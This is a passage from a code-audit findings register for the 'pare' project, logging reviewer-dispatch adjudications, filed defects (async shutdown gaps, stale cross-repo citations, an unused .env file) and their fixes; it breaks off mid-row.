    `.venv/bin/python docs/audit/qwen/sweep_rejects.py` and read its per-file
    `locatable=` column, which is what the 222 is the sum of. (An earlier
    revision of this line said "118 across 9 files" by subtracting only
    agent.py's 96 and bench's 8 while listing `_http.py` as outstanding in the
    same breath as adjudicating it; the per-file list summed to 115 and
    contradicted its own total, which is the tell.) The sweep's
    222 total and its "11 source files" both reproduce EXACTLY; a p5-only
    enumeration gives 219 across 10 and is wrong.
- **`pare/tui/app.py` RECOVERY SUB-AUDIT — COMPLETE 2026-11-27. ALL 96 LEADS
  ADJUDICATED (95 locatable + the 1 unlocatable), six dispatches, FOUR findings
  filed: A4 [A][Low], W30 [W][Low], W31 [W][Low], W32 [W][Low].** Opened the
  same day with 95 locatable leads grouped into six tasks (labelled **G1-G6**
  so they cannot be confused with the A-class finding IDs A1-A4) BY RISK rather
  than by size, and the groups partition the 95 exactly (verified by summing
  them: 24+27+15+10+14+5).
  **THE 96th, UNLOCATABLE LEAD — adjudicated CONSISTENT, zero findings.** Its
  quote is the bare call `self._write_transcript(`, which occurs **11 times**
  in the file, so no unique site could be assigned — the same shape as
  `pare/agent.py`'s seven T7 leads, whose quotes were `"""`. Claim: "the
  function writes the transcript with the daemon's PID and logs path", of
  `_detect_or_spawn_daemon`. **HOLDS**: `:663-665` is
  `self._write_transcript(f"[pare-daemon ready — PID {result.pid}, logs at {logs}]")`,
  carrying both values, and `:661` sets
  `logs = result.log_path if result.log_path is not None else "none (log dir unwritable)"`
  so the "logs at" field is never `None`. The lead's own recorded line (665) is
  the closing parenthesis rather than the f-string.
  **SCOPE NOTE, per the canonical-instrument rule:** `sweep_rejects.py` reports
  `p5_claims__pare_tui_app  quote_mismatch=96 (new=96 locatable=95)`, which is
  the authority for both counts. A locator written ad hoc during this closeout
  disagreed — it reported 95 of 96 as unlocatable, because it did not strip the
  `"""` prefix that the canonical locate strips — and the canonical figure was
  used. Second instance this audit of a mirror instrument inheriting its
  author's assumptions.
  **WHAT THE SIX DISPATCHES WERE WORTH, stated plainly because it bears on how
  the remaining recovery should be run:** two of the four findings (W31, W32's
  underlying split) were found by synthesis or by the dispatch catching
  synthesis, and **every one of the dispatches' own headline findings was
  refuted or re-framed** — G4's two (one self-refuting), G2's four CONTRADICTED
  verdicts on true claims, and eleven "has no test" findings that this register
  does not take. Their value was elsewhere and was real: the G1 dispatch
  reached A4's mechanism blind and supplied a better reachability argument than
  synthesis had (`textual/app.py:2300`), the G5 dispatch produced the
  indicator-vs-content distinction, and the G6 dispatch caught synthesis
  crediting a quantifier it had not checked (W32). **Dispatches earned their
  keep as independent readers and as a check on synthesis, not as finders of
  findings.**
  - **G3 approvals (15) — DONE. ZERO NEW FINDINGS.** `:901-931`
    (`handle_tool_approval_request`, `_send_approval_response`). Run FIRST
    despite being neither the largest nor the first in the file, because it is
    the operator's security boundary. **None of the 15 claims is about identity
    or abandonment** — they are all about non-blocking behaviour and exception
    safety — so the brief withheld synthesis's work and asked for an
    enumeration of every way the modal can go away. The dispatch produced the
    complete table and the right answer: **no path leaves the daemon waiting**,
    guaranteed by `pare/tui/widgets/approval.py:133-137` whose own docstring
    names the hazard ("Closing the modal without an explicit decision (Escape)
    must deny, never leave the daemon waiting on a decision that never comes").
    Synthesis's specific worry — `_send_approval_response` is annotated
    `response: ToolApprovalResponseMessage` while a `push_screen` callback
    receives whatever `dismiss()` passes, so a bare `dismiss()` would hand it
    `None` — does not arise: `_resolve` (`approval.py:139-147`) is the single
    funnel and every exit goes through it. **Identity is safe by construction**:
    `approval.py:142` `proposal_id=self.request.proposal_id`, one modal per
    request, so two approvals cannot cross. **F3 REFUTED** — it answered
    "guarded identically: no" because the chat path writes its `you>` echo
    before the try, but the claim is about the GUARD and both are `try` /
    `except Exception as exc` / `logger.exception` / `_write_transcript`; the
    echo is a separate documented feature (`:804-805`). **F1/F2 are W9 sites**
    and the reviewer labelled them so while filing them anyway; the stale
    citations are real and already filed, and the control they point at is
    **intact and STRONGER than the docstring quotes** — `risk_pool.py:586-587`
    rejects a whitespace-only justification, which the quoted code does not.
    **Recorded, not filed:** the failure line `[approval response not sent:
    {exc}]` does not name the decision, so a later transcript read cannot tell
    an approve from a deny — below the bar, since the only reader is the
    operator who just decided. The reviewer also resolved two leads synthesis
    had left as framework internals, citing `textual/app.py:3263-3283` for
    `_handle_exception` → `panic`/`_fatal_error` → `self.exit()`. Rule 46.
    Report: `subaudit_g3_approvals.1.verified.md`.
  - **G1 spawn/daemon lifecycle (24) — DONE 2026-11-27. A4 [A][Low] filed by
    synthesis, and THE DISPATCH FOUND THE SAME MECHANISM INDEPENDENTLY — the
    first dispatch this session where the withholding provably held.** Span
    72-703. A4 was filed before the brief went out, so under rule 47 the
    context was NOT regenerated first: `INDEX.md` stayed at 156 lines with zero
    occurrences of "A4", verified by grep before dispatch. Asked blind for a
    statement-by-statement walk of `_reap_owned_daemon`, it produced exit path
    "(c) shield raises CancelledError → NOT caught (CancelledError is subclass
    of BaseException, not Exception) → propagates out of `_reap_owned_daemon` →
    PID reaped? NO (line 717 never reached)". **It then declined to FILE it,
    marking `:712` CONSISTENT on unreachability — so the facts agree and only
    the filing judgment differs**, which A4's row records explicitly.
    **Its reachability argument SUPERSEDED synthesis's and A4 now cites it**:
    rather than "nothing cancels `on_unmount`", Textual *deliberately protects*
    its shutdown — `textual/app.py:2300` `await asyncio.shield(app._shutdown())`
    with `:2301-2302` `except asyncio.CancelledError: pass`, the only other
    call site being `:2214`'s plain await in the `run_test` pilot. **Q4 was
    answered exactly as instructed**: told it had no shell and must not guess,
    it marked `_daemon_command`'s "checked on agenthost" parenthetical NEEDS
    MEASUREMENT with commands, and separately settled the WorkingDirectory
    claim from the repo, quoting
    `deploy/systemd/pare-daemon.service:24` and adding a citation synthesis had
    missed (`app.py:111-113` mirrors the unit by returning `SpawnCwd(cwd=root)`).
    **Synthesis measured the host claims itself**: this host IS `agenthost`, a
    plain PATH still does not resolve `pare-daemon` (the docstring's own
    recorded measurement, re-verified), and `.venv/bin/pare-daemon` exists and
    is executable so the bare-name fallback never fires here. **Two reviewer
    errors, both with right conclusions**: it claimed the spawn task "is never
    awaited anywhere" (false — `on_unmount:683` awaits it right after
    `:681`'s cancel, with `:684` catching `CancelledError` explicitly), and its
    `:655` verdict conflates the shield protecting the executor future with the
    awaiting coroutine, which genuinely is cancelled by design. Confirmed and
    worth recording: `_record_spawn`'s idempotency flag is set at `:620`
    **before** the `:621` cancelled/exception check, so a late callback cannot
    resurrect a reaped PID; `_systemd_unit_enabled` catches `FileNotFoundError`
    (`:183`) before the broader `OSError` (`:185`), the correct order; and
    `on_unmount:692-694` removes the SIGHUP handler only AFTER the reap, so a
    second SIGHUP lands on `self.exit()` rather than SIG_DFL killing the
    process mid-reap. Report: `subaudit_g1_spawn.1.verified.md`.
  - **G4 signals/session (10) — DONE 2026-11-27. W30 [W][Low] filed, re-framed
    from a dispatch finding that was wrong as filed.** Span 476-530. Synthesis
    adjudicated all 10 CONSISTENT first, measuring the two that cannot be
    settled from `app.py` alone: "it is in its own session, so it gets no
    hangup" rests on `pare/tui/daemon_lifecycle.py:419` `"start_new_session":
    True` in the Popen kwargs — **real, so the SIGHUP rationale stands** — and
    "confined to this one call site" is true of the private write at `:486`.
    **The dispatch's two findings were both REFUTED, and the second was
    self-refuting.** F1 [Medium] "docstring falsely claims ... confined to this
    one call site" counted the METHOD's callers (`:578`, `:835`) when the
    sentence bounds the private-attribute reach; re-filed narrower as W30,
    which records that the claim is TRUE as meant and that the demonstrated
    misreading is what makes the wording filable. F2 [Low] "SIGHUP handler
    docstring rationale is inverted" claimed `:526`'s parenthetical explains
    why the daemon is SAFE rather than why the handler is needed — but the
    docstring says the default action "kills the process without running
    on_unmount -- **orphaning a daemon we spawned** (it is in its own session,
    so it gets no hangup)", where the parenthetical explains precisely why the
    daemon is orphaned instead of dying with us. **The dispatch's own
    supporting sentence restates that correctly and then calls it inverted.**
    Its Q4 answer also substituted the `hasattr(signal, "SIGHUP")` guard
    (`:531-532`) for the main-thread guard (`:533-534`) that the question
    asked about, though its verdict line names the latter correctly. Its nohup
    reasoning IS right: under `nohup` SIGHUP is `SIG_IGN`, so `:535`'s
    `!= SIG_DFL` fires, the handler is declined, and "SIGHUP cannot kill us
    anyway" holds.
  - **G2 `_build_uart_pane` (27) — DONE 2026-11-27. W31 [W][Low] filed by
    synthesis; the dispatch marked FOUR true claims CONTRADICTED.** Span
    415-454; 21 of the 27 had arrived `cannot_tell_from_this_file`, which is
    why the brief pushed the reviewer into the other files. The docstring
    describes a crash it claims to have fixed, and **the description is
    accurate in every part**: `_log_activity` -> `self._daemon_session.send(msg)`
    -> `pare/tui/session.py:102-110` `send` (body `await self._conn.send(msg)`)
    -> `agent_core/client.py:53`
    `assert self.writer is not None, "connect() before send()"`, re-verified
    character for character including the message string. **The dispatch marked
    R2.1-R2.4 CONTRADICTED on one mistake**: it read `uart.py:454`
    `if self._daemon_session is None: return` as covering the
    "session exists but never connected" case. **It does not — that session is
    not `None`** — and the brief had asked for exactly that distinction. Its own
    next paragraph then gives the right answer ("the crash is avoided by
    construction: `daemon_session=None` at build time, set only after
    `on_mount` confirms connection"), which is a restatement of R2.4, the claim
    it had just marked CONTRADICTED — rule 49's shape for the second time in
    two dispatches. **The protection is structural, and the `is None` guard is
    load-bearing for a DIFFERENT window**: `:469` builds the pane with
    `daemon_session=None`, `:578` attaches only after `:576` sets
    `_daemon_connected = True`, `:835` detaches to `None` on disconnect — and
    `uart.py:454` is what makes the pre-connect and post-disconnect windows
    silent, since `base.py:96-113,176` starts the poll timer at mount
    regardless of the daemon. Everything else HOLDS, traced end to end: the
    `fake=True` flag reaches the screen (`uart.py:110,118` ->
    `panes/base.py:69,87` -> `widgets/statusbar.py:101-102` `health = "fake"`
    -> `:105` `f"{type(pane).__name__}[{health} cursor={pane.cursor}]"`, with
    `:97-100` carrying the same rationale the app.py docstring gives, and
    `fake` deliberately outranking a FAIL state); `hardware_endpoint` returns
    the env value without touching a file; and the spec citation resolves —
    `docs/superpowers/specs/2026-09-20-bench-integration-design.md:202` is
    `### 5.1 pare-tui env-var wiring`. **W31 is synthesis-only**: the dispatch
    wrote `_log_activity`'s true location (`uart.py:444-480`) in its own Q1
    chain and never compared it with the `:290-312` the docstring cites.
    Report: `subaudit_g26_uartpane_init.1.verified.md`.
  - **G5 message/IO (14) — DONE 2026-11-27. ZERO FINDINGS, and the race claim
    holds for a reason stated in NEITHER the docstring nor the dispatch.** Span
    217-880. The claim under test was `_sync_live_reply`'s "Hiding is immediate;
    showing waits for that render, so the block is **never revealed still
    holding the previous, committed reply**" (`:756-761`). Mechanism, agreed by
    both sides: `:778` captures `(text, generation)` together and `:784`
    re-adds `-streaming` only `if text and generation == self._live_generation`,
    where `_commit:753` bumps the generation — so a render in flight when a
    reply commits cannot reveal the stale block. **The dispatch added the sharp
    observation that synthesis had missed: the generation check guards the
    INDICATOR, not the CONTENT — `:783` `await live.update(text)` still writes
    the stale text into the widget in that same iteration.** That is correct,
    and the reason it is harmless is in a third file that neither the docstring
    nor the dispatch names: `pare/tui/widgets/transcript.py:99-102` sets
    `self.live = ""` as it commits, and `:116` shows token messages only GROW
    `live` without committing, so `_turn.live` is **always** empty at
    `_commit:754` and `:766-767` therefore removes `-streaming`
    **synchronously** on every commit. The stale content exists only while the
    block is hidden, which is exactly what the docstring's "revealed" claims
    and no more. **Lost-render window checked and absent**: between `:776`'s
    flag test and the task's completion, a returning coroutine's Task is marked
    done inside the same loop step, so `:769`'s `done()` test cannot observe a
    still-pending task whose loop has already exited. Also confirmed: the
    `you>` echo is written at `:806` before the send at `:812` and survives a
    failure; `action_show_help:862-863` really does route F1 through
    `_submit_line("/help")`; `watch_theme:878-884` persists via `save_theme`.
    **Six dispatch findings (F3-F8) were all "has no dedicated test" and none
    is filed**: every one is factually TRUE (`is_sendable` genuinely appears
    only at `:215` and `:803`, with zero test references), but none alleges a
    false statement, and this register records docs-vs-code drift and code
    defects. They are recorded under `## Tests` instead. F5 was additionally
    wrong on its own terms — see that note.
  - **G6 init (5) — DONE 2026-11-27. W32 [W][Low] filed, and THE DISPATCH
    CAUGHT A GAP IN SYNTHESIS'S OWN ADJUDICATION.** Span 350-354. Both "only"
    claims hold under census: `self.systemd_managed` has exactly one
    behavioural read, `:573`, inside the attach-failure branch (every other hit
    is the `LaunchPolicy` field at `:165`/`:209-212`, the parameter at `:346`,
    or `main()`'s wiring at `:942`); and `auto_spawn=True` is produced only by
    `launch_policy` (`:212`), which only `main()` calls (`:936`), the sole other
    setter being a test helper. `tui_config_path`'s default resolves as
    documented via `prefs.py:20-27`, whose own docstring adds the XDG-spec
    precision (an empty or relative `XDG_CONFIG_HOME` is ignored) that app.py's
    shorthand omits — documented at the authoritative site one call away, so
    not filed. **But "tests pass a tmp path" is FALSE of
    `tests/test_tui_app_integration.py` (8 constructions, 0 passes), and
    synthesis had marked the lead CONSISTENT after finding the tmp path in the
    OTHER test file.** That is rule 42's failure mode — settle the easy half,
    credit the rest — recurring one session after rule 42 was written; the
    dispatch marked it PARTIALLY HOLDS with the right reason. Escalated by
    synthesis from a doc defect into a measured one: `XDG_CONFIG_HOME` is unset
    here, `~/.config/pare/tui.json` exists and holds `{"theme": "ansi-light"}`,
    a valid built-in, so those eight apps mount with the developer's theme
    while CI mounts on Textual's default. See W32 for why the fix belongs in
    the tests rather than the prose, and for the second-theme-change write path
    that `watch_theme:881-882`'s getattr default currently suppresses. New
    rule 50.
- **The SEVEN SMALL FILES recovery sweep — DONE 2026-11-27. 20 of 20
  adjudicated; W28 [Low] and W29 [Low] filed; W27's fix shape improved.**
  `pare/tui/panes/uart.py` 5, `pare/arcticbase.py` 4, `pare/protocol.py` 3,
  `pare/tools/read_vault_doc.py` 2, `pare/project_slug.py` 2,
  `pare/heartbeat.py` 2, `pare/commands/health.py` 2. One dispatch covered all
  seven. **WITHHOLDING FAILED ON THIS
  DISPATCH AND THE FAULT WAS SYNTHESIS'S** — W28 and W29 were filed and the
  context REGENERATED before the brief was sent, so `INDEX.md` lines 88-89
  carried both findings' titles, and every brief requires reading `INDEX.md` in
  full with a receipt. Line 89 even truncated reads "is true of the two walks
  a[nd false of their callers]", i.e. the answer to the question asked blind.
  **So this dispatch's agreement is NOT independent confirmation**, and its
  "verdict right, reasoning false" shape on W29 is best explained as
  confabulation from a leaked answer rather than insight. The W28 half still
  holds, because there the headline leaked too and it STILL answered "stated
  reason is the real mechanism: yes" against its own four sub-answers. Rules 45
  (rescoped) and 47 (dispatch BEFORE regenerating). On the flock question
  it independently established all three facts that make up W28 and then
  concluded the stated reason WAS the real mechanism; on the slug invariant it
  concluded correctly that "always" fails but argued it from `_active_slug`
  catching an exception that is never raised, and chasing where it pointed
  (callers, not walks) produced W29. Confirmed and worth recording:
  `uart.py:76-79`'s marker-spoofing defence is sound **by construction** —
  device text is appended with the flag hardcoded false at `:260`
  `self._append(line, False)`, so a hostile board controls the bytes and not
  the flag; `arcticbase.py`'s `PUBLISHABLE_KINDS = frozenset({"md","file"})`
  (`:36`) is enforced at `:131` and `publish_report` has no `kind` parameter;
  `read_vault_doc.py` contains no filesystem call of any kind. And
  `protocol.py:17-18`'s cross-file citation `pare/capture_store.py:59-69` is
  **accurate** — the one true clause in an otherwise false sentence. Report:
  `subaudit_smallfiles.1.verified.md`.
- **`bench/status_server.py` recovery leads — DONE 2026-11-27. 8 of 8
  adjudicated, ZERO FINDINGS, and the corpus's ONLY `contradicted` verdict is
  SPURIOUS.** No dispatch: the file already had two passes (dispatch 17, and
  step 7c-ii on the poweroff path specifically), four of the eight leads fall
  inside step 7c-ii's settled territory, and the one claim that cannot be
  closed here cannot be closed by a reviewer either, since it needs the Pi.
  - **B1 was the only lead in all 222 marked `contradicted`, and it is a
    MISPARAPHRASE.** Recorded claim: "There are five probe candidates",
    evidence `PROBE_ORDER = ("network", "arcticbase", "heartbeat", "project")`
    — four. The source says no such thing: `bench/status_server.py:14-15` is
    "**Probes run in order and stop at the first failure.** §10 says there are
    five candidates when something does not arrive; a screen that reddens three
    at once sends the operator hunting." That cites §10's five DIAGNOSTIC
    candidates to justify fail-fast ordering; it is not a count of probes.
    §10 (`docs/superpowers/specs/2026-09-06-arcticbase-artifacts-design.md:489`)
    is "five candidates: tailnet, ArcticBase, daemon, worker, drive", and the
    program that probes all five is a DIFFERENT one — `scripts/bench_doctor.sh`,
    whose five sections are `1. tailnet` (`:49`), `2. arcticbase` (`:59`),
    `3. daemon heartbeat` (`:72`), `4. worker on this Pi` (`:87`),
    `5. artifact drive` (`:99`), mapping one-to-one and in order onto §10. So
    `bench/INSTALL.md:200`'s "Five probes, naming which of the five candidates
    is at fault" and its "Probe 4 reads the worker's port" are both EXACTLY
    right, and the status page's four probes are a deliberately different set.
    **Synthesis's own first hypothesis — that INSTALL.md's "Five probes"
    contradicted `PROBE_ORDER` — was wrong, and reading the lines around the
    grep hit rather than filing on it is what caught that.**
  - **B8 is TRUE and now stronger than the docstring claims, with its limit
    stated.** `_origin_is_same_site`'s docstring (`:545-546`) rests its CSRF
    argument on "The bind is loopback (main() defaults --bind 127.0.0.1), so
    only something ON this Pi can reach the endpoint at all." MEASURED: the
    default is real (`:639` `ap.add_argument("--bind", default="127.0.0.1")`),
    **and the deployed unit does not rely on it** —
    `bench/systemd/pare-bench-status.service:28` passes `--bind 127.0.0.1`
    explicitly. **LIMIT, stated here rather than buried:** that is the REPO's
    copy of the unit; the live unit on the Pi was NOT read, because
    `ssh pare-bench` timed out (Q9 — the Pi is not powered on now). A deployed
    copy needs provenance, so the live bind remains unverified. S1 established
    that the pattern is checkable (it diffed an installed unit byte-identical
    against the repo) — for the daemon host, not this Pi.
  - **The CSRF defence is WIRED, which was worth checking and is not a
    finding.** `:597` `if not _origin_is_same_site(self.headers.get("Origin")):`
    guards the `/power/off` route resolved at `:594`. A well-argued check that
    nothing calls would have been the expected defect here; it is called.
  - B2, B3, B4 confirmed verbatim against `:268`, `:270-271` and `:402`
    respectively — including `:402`'s precision that the tick uses
    `performance.now()` deltas, "NOT the clock", so it is "unaffected by the Pi
    having no RTC".
  - B5, B6, B7 (shutdown-safety rationale, polkit authorization, `systemctl
    poweroff` as `pare`) all arrived `cannot_tell_from_this_file` and all sit
    inside **step 7c-ii**, which tested all ten premises of
    `deploy/polkit/50-pare-poweroff.rules`, filed S4, and refuted one sub-claim
    in the reassuring direction. Not re-opened.
  - **`pare/tools/_http.py:89`**, the single lead from
    `p1_timeouts_waits`, is also a quote-only pointer (`await
    asyncio.sleep(poll_interval_s)`) and is **not a finding**: the loop is
    deadline-bounded — `:70` sets `deadline = loop.time() + timeout_s` and
    `:84` raises `RuntimeError` past it, before the sleep. Worst-case overshoot
    is one poll interval, which is the normal shape.
- Spans total 96 and the groups partition it exactly (verified by summing the
  groups and diffing against the extracted set). Gaps between task spans —
  notably `:736-814`, which holds W10's and X8's cited lines — carry NO
  recovered leads; they are not skipped, there is nothing there to adjudicate.


DISPATCH 51 (`pare/tui/widgets/approval.py`, 11 leads, 10 recovered) — W9,
and the first time the audit has named the COMMIT that broke a rotting
literal. The reviewer filed the two stale `risk_pool.py` cites in the widget
docstring and, running the dispatch-50 class sweep itself, found two more in
`tests/test_tui_approval.py`. Synthesis merged all four into one finding,
widened the sweep from `risk_pool\.py:` to the whole agent_core citation
class and found a FIFTH in `pare/agent.py:515` — a closed file — then used
git access the reviewer did not have (`/mnt/secondary/projects/agent_core`)
to settle what the reviewer could only bracket: all five cites were EXACT at
v1.10.0, still exact at v1.11.0, and all five broke at v1.12.0. The breaking
commit is PARE `49ba3bc`, whose entire diff is one line of `pyproject.toml`.
That fact REVERSES the reviewer's Q-A ruling (it had argued a versioned
dependency is a lesser hazard than W8's because the break is "a reviewable
pin-bump commit"): the commit is reviewable and the damage is invisible in
it, so the hazard is equal to W8's and the diff that causes it passes review
by construction. The census matters as much as the finding — 26 agent_core
citations exist and only 5 are stale, all in the two files that moved, so
the defect is not "citing a dependency" but that nothing re-checks the cites
when the pin moves. Also the fourth consecutive dispatch with no counting
issue, and the first where synthesis corrected a finding of its OWN: W8's
"every cross-repo citation in `pare/`" was over-broad and is now narrowed to
the worker kit.


DISPATCH 52 (the p6 analytical pass, the last of step 2) — five findings, the
S class opened, and the biggest single defect found by the audit. **S2: the
documented `.env` path is dead.** QUICKSTART's section 3 is titled
"Configure" and instructs `cp .env.example .env`; nothing in the repo reads
`.env`, nothing between sections 3 and 4 exports it, and nothing logs the
effective config — so an operator follows the documented steps, sees the
documented success line, and runs on defaults with no signal. Raised from the
reviewer's Low to Medium: `PARE_COLLECTION_ID` fails silently, and the
finding subsumes D2, because the problem is not that 8 of 23 keys are
undocumented but that the 15 documented ones are inert too.

The dispatch's most useful output is an ORDERING, which the reviewer did not
state: S2 currently MASKS D3 and D4. Both are dormant only because the file
they live in is never read, so adding a dotenv loader to "fix" S2 turns two
dormant documentation defects into live behaviour change in one commit.

D3 is the rotting-literal class with a third mechanism — a VALUE that was
exact when written and rotted when a subclass shadowed the field it mirrored
(`41f8fa8` shows `PAREConfig` had no `model` field at the time, so
`.env.example:5` then equalled the effective default). W7 was a wrong
mechanism, W8/W9 were line numbers broken by another repo; this one is
neither, and nothing in either file can detect it.

Q-A — the inverse check asked for in the brief — paid off and was then found
understated. The reviewer applied the p4 lesson to p6 and found
`PARE_PROJECT_MARKER` has two live sites where p6a reported one. Synthesis
re-measured all 23 summary rows and p6a is wrong for SEVEN of 23: six keys
reported with no default at all that each have one in source, plus the missed
shadow. Two of the five summary fields (`defined_in`, `referenced_in`) are
empty in every row of the pass.

Synthesis's own measurement was wrong first and the error is the instructive
part: it reported 17 summary rows when there are 23. The recovery method —
`reflow`'s `other` bucket plus a trailing-comma repair — structurally cannot
see rows whose `defaults_differ` is `[]`, because an empty list has no
trailing comma. It silently dropped exactly the six rows the repair was not
needed for, and those six were the interesting subset. Fourth broken-ruler
instance, after `mkbrief.py`, `sweep_rejects.py` and X6's citations.

Also the first NULL result from the `quote_mismatch` class: p6c's 7 rows all
cite `pare/config.py:52` with the text of `:53` — off by one, correctly
rejected. Worth carrying into the recovery sub-audit, because it shows the
class is not uniformly substantive.

Steps 3–8 pending (see
"Not yet covered").

Citation base: leads are cited against the audit base `main @ 050751e`
(recorded in `docs/audit/notes.md` step 1, which also ran the mechanical
quote check). Every commit after the base is audit docs/tooling only (at the
time of writing HEAD is `cdb9721`), so the tree is code-identical, and the
live daemon (pid 1560, started Thu Nov 12 20:30:53 2026) runs the same code —
see the provenance block in notes.md.

Inputs: Qwen inventory passes p1–p5 over 42 substantive `pare/` + `bench/` +
`scripts/` files (41 carry leads; the other pass outputs are `{"none":
true}`) plus the p6 config surface (p6a_code / p6b_units_deploy /
p6c_gapfill subsets). Census — cite the command, not a number:
`.venv/bin/python docs/audit/qwen/census.py docs/audit/qwen/out` (run
2026-11-15). Mechanical main-quote check: 2165/2165 cited rows exact —
1970 per-file p1–p5 leads + 195 cited p6 rows (the 19 p6 summary rows carry
no main citation by design). The only citation artifacts in the inventory are
the 4 "nowhere" evidence rows, hand-checked genuine (notes.md step 1).

## A — async and concurrency

| # | Finding | Where | Severity |
|---|---|---|---|
| A1 | `ashutdown` has no `except` between its `try` and `finally`: the `await self._drain_pane_activity_queue(timeout=5.0)` at :368 sits in a bare try/finally (:349–386), and `_drain_pane_activity_queue` catches only `asyncio.TimeoutError` internally (:426). Any other exception escaping the drain propagates out of the try, skipping the pane-activity task cancellation (:369–373) and `worker_manager.stop_liveness()`/`close_all()` (:374–382) — worker subprocesses could be left running — while the `finally` (:383–386) still closes the capture stores. The only exception the drain realistically raises today is `CancelledError` (ashutdown's own task cancelled mid-drain), which correctly propagates — a defensive gap, not live misbehavior. Filed by subagent dispatch 1; synthesis re-adjudicated CONFIRMED by ranged reads (agent.py:348–386, 402–437). **FIXED 2026-11-28 in `3874924`.** The drain now has its own `try/except Exception`, logging a warning and falling through to the pane-task cancellation and `stop_liveness()`/`close_all()` below. `except Exception` and NOT `BaseException`, deliberately: a CancelledError here means `ashutdown`'s own task was cancelled mid-drain, which this row says must still propagate, and a SECOND test pins that so the fix cannot later be "improved" into swallowing everything. The trigger is injected (AsyncMock raising RuntimeError), since the row is right that nothing realistically raises here today. Paired with A2 in one round because they are the same shape in opposite halves. **AMENDED 2026-11-28 in `015f23b`: THE FIRST FIX WAS INCOMPLETE, AND THIS ROW IS WHY.** The `a12` reviewer dispatch (F2) found that `except Exception` still let a CancelledError skip `pane_task.cancel()`, `stop_liveness()` and `close_all()`. MEASURED on that build: stop_liveness False, close_all False, capture-store close True -- the exact harm this finding was filed for, arriving by the one route **this row waved through** as "the only exception realistically raised today is CancelledError, which correctly propagates". That clause was wrong: propagating is right, taking the teardown with it is not. The cancel is now recorded, the teardown completed, and the cancel re-raised -- the A4 shape, one commit later. Teardown awaits after an absorbed cancel go through a `_shielded` helper, since the task is still a cancellation target and a second delivery would abandon the teardown half-done. The reviewer was also right (F1/F4) that the cancellation test's `_capture_stores.close_all` assertion was vacuous -- the outer `finally` makes it true in every implementation -- and (F5) that replacing the guard's `logger.warning` with a bare `pass` passed every test, leaving a shutdown-path guard with no diagnostic value tested. Both closed; all three mutants verified failing. | `pare/agent.py:349–386` (+ `:402–437`) | Low |
| A2 | `submit`'s `finally`-await is unguarded: the write attempt's `except` (:390) captures the send failure into `error` without re-raising, and the `await self._log_activity("sent", ...)` in the `finally` (:392–393) is NOT covered by that except — if `_log_activity` raised, the operator's "send failed" marker (:394–395) would be skipped and the captured send exception lost from the pane (the `_log_activity` exception would surface through Textual's handler machinery instead). No realistic trigger today: `PaneActivityMessage` is a plain `@dataclass` with no validation (pare/protocol.py:13–33), so the construction at :456–465 cannot raise, and `_log_activity`'s only await — the daemon-session send (:467) — is itself `try/except Exception`-guarded (:466–478). A defensive gap, not live misbehavior; the mirror of A1 (there a MISSING except skips daemon cleanup; here an UNGUARDED finally-await skips the error display). The file's own comment (:131–138) anticipated the session-send raise and guarded it — the one remaining unguarded await is the finally-await. Filed by subagent dispatch 10 task 1 (p2:B:10, mislabeled part-B — the await sits in a try/finally); synthesis re-adjudicated CONFIRMED by ranged reads (uart.py:386–395, :444–481, :131–138; pare/protocol.py:13–33; base.py:213–218). **FIXED 2026-11-28 in `3874924`.** The `finally`-await is wrapped, and the handler MARKS the logging fault (`activity log failed: ...`) rather than discarding it, so the operator learns both facts instead of neither. The `send failed` marker below now always runs. Rationale recorded at the site: a logging fault must never outrank reporting the operator's own failed write, which is the thing they are waiting to learn. **AMENDED 2026-11-28 in `015f23b`: the first fix MOVED the gap rather than closing it.** The `a12` dispatch (F3) found that marking the logging fault from inside the handler put `_mark` -> `_append` -> `log.write` on the path, and `_append` guards only `NoMatches` (for the unmounted case) -- so a RichLog that exists but raises on write skipped the "send failed" marker exactly as before. Fixed by PRIORITY rather than a third layer of guards, which is also why the `finally` is gone: the operator's own failed write is marked FIRST, the logging fault after, where it cannot pre-empt it. Only the low-priority marker is suppressed; if the operator's send failure cannot be shown, that should be loud. **A THIRD INSTANCE OF THE CLASS (F6), from the sweep the brief asked for:** `_flush_observed` awaited `_log_activity` unguarded, and the three lines after that await are what make a flush single-shot -- an exception skipped all three, so the buffer kept the bytes it had just tried to emit, the next poll appended to them, and the same data was re-sent with a `cursor_start` that no longer described it, on a Textual timer, repeating every poll with nothing surfaced. Reset now happens in a `finally`; the failure is reported through the `_log_send_failure_marked` streak mechanism `_log_activity` already uses, because a marker per poll would bury the device output the pane exists to show. | `pare/tui/panes/uart.py:386–395` (+ `:444–481`) | Low |
| A3 | `start()` hangs forever and silently when the client factory raises: `_own()` runs `client = self._client_factory(self.endpoint)` at :132 OUTSIDE the `try` that opens at :133, so a factory exception never sets `_connect_error` and never reaches either `_ready.set()` (:143 error path / :146 success) — `start()`'s `await self._ready.wait()` (:121, NO timeout) then never completes. In production terms the pane's `on_mount` → `attach()` (:196, self-start per :189–194) → `start()` hangs permanently (until the mount task itself is cancelled, e.g. app shutdown); nothing displays an error on this path. The failure is also invisible: `start()` holds the failed Task in `self._owner` (:118) for the source's lifetime, so asyncio never emits "Task exception was never retrieved", and `_own` has no logger call on the path. The sibling paths are correctly guarded — connect/initialize failures ARE caught by `except BaseException` (:136), stored (:137), same-task-closed (:141–142, the module's anyio-scope affinity invariant), and re-raised to `start()`'s caller (:122–124); only the factory call precedes the guard. NOT reachable via the shipped path: `app.py:_build_uart_pane` (:456–463) constructs `McpConsoleSource` only when `hardware_endpoint(os.environ)` (app.py:120–158) is non-None — empty env value and non-string/empty YAML endpoint both resolve to None → `FakeConsoleSource` — and `MCPClient.__init__` (agent_core/workers/client.py:60–79) raises `ValueError` only on a falsy endpoint or endpoint+command, neither possible through that construction. Reachable via the public API (`McpConsoleSource(endpoint="").start()`) and the documented `client_factory` test seam (:83, :88–92). A defensive gap, not live misbehavior; the category is A (not the Q the subagent filed) because the consequence is a permanent, silent, non-self-healing hang of a long-lived async lifecycle task — A-class availability, the same "defensive gap" class as A1/A2, unlike the loud/self-limiting Q1/Q3. Filed by subagent dispatch 25 (p1:121, filed [Q][Low]); synthesis re-adjudicated CONFIRMED with category correction Q→A by ranged reads (mcp_console.py:107–152, app.py:120–158 & :456–463, agent_core/workers/client.py:54–95, tests/test_tui_mcp_console.py). **FIXED 2026-11-28 in `47ed59e`.** The factory call got its OWN `try`, separate from the one below rather than a widening of it, because that handler closes `client` -- which does not exist when the factory itself raised. Nothing to close on this path, so the module's same-task-close invariant is untouched. **THE TEST IS WRAPPED IN `asyncio.wait_for` ON PURPOSE:** without it a regression here does not fail a test, it HANGS THE WHOLE SUITE, which is how this class of defect escapes notice; verified RED, the test fails with `TimeoutError` 